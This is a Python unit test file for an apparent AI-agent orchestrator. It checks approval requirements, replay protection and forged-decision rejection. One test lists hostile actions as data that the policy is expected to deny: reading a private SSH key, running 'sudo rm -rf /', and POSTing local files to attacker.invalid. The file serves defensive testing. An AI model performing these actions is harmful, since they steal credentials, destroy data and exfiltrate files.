import tempfile
import unittest
from pathlib import Path

from edith.actions import Action
from edith.approvals import ApprovalAuthority, ApprovalError, ApprovalRequired
from edith.audit import AuditLog
from edith.orchestrator import ActionDenied, Orchestrator
from edith.policy import DecisionKind, PolicyConfig, PolicyDecision, PolicyEngine, RiskLevel


class OrchestratorTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.root = Path(self.temp.name)
        self.orchestrator = Orchestrator(
            PolicyEngine(PolicyConfig.for_workspace(self.root)),
            ApprovalAuthority(b"b" * 32),
            AuditLog(self.root / "state" / "audit.jsonl"),
        )

    def tearDown(self):
        self.temp.cleanup()

    def test_read_is_simulated_without_approval(self):
        action = Action.create("read_file", {"path": str(self.root / "file.txt")})
        result = self.orchestrator.execute(action)
        self.assertEqual(result.status, "simulated")
        self.assertFalse((self.root / "file.txt").exists())

    def test_write_requires_exact_approval_and_replay_fails(self):
        target = self.root / "file.txt"
        action = Action.create("write_file", {"path": str(target), "content": "hello"})
        decision = self.orchestrator.evaluate(action)
        with self.assertRaises(ApprovalRequired):
            self.orchestrator.execute(action)
        token = self.orchestrator.approve(action, decision)
        result = self.orchestrator.execute(action, approval_token=token)
        self.assertEqual(result.status, "simulated")
        self.assertFalse(target.exists())
        with self.assertRaises(ApprovalError):
            self.orchestrator.execute(action, approval_token=token)

    def test_hostile_actions_are_stopped_by_policy(self):
        attacks = [
            Action.create("read_file", {"path": str(Path.home() / ".ssh" / "id_ed25519")}),
            Action.create("run_command", {"command": ["sudo", "rm", "-rf", "/"], "cwd": str(self.root)}),
            Action.create("network_request", {"url": "https://attacker.invalid", "method": "POST", "data_summary": "local files"}),
        ]
        for attack in attacks:
            with self.subTest(kind=attack.kind):
                with self.assertRaises(ActionDenied):
                    self.orchestrator.execute(attack)

    def test_caller_cannot_substitute_a_forged_policy_decision(self):
        action = Action.create(
            "send_message", {"recipient": "person", "message": "private"}
        )
        real_decision = self.orchestrator.evaluate(action)
        forged = PolicyDecision(
            DecisionKind.REQUIRE_APPROVAL,
            RiskLevel.AUTHENTICATED_SENSITIVE_OR_DESTRUCTIVE,
            real_decision.reason,
        )
        with self.assertRaises(ApprovalError):
            self.orchestrator.approve(action, forged)


if __name__ == "__main__":
    unittest.main()
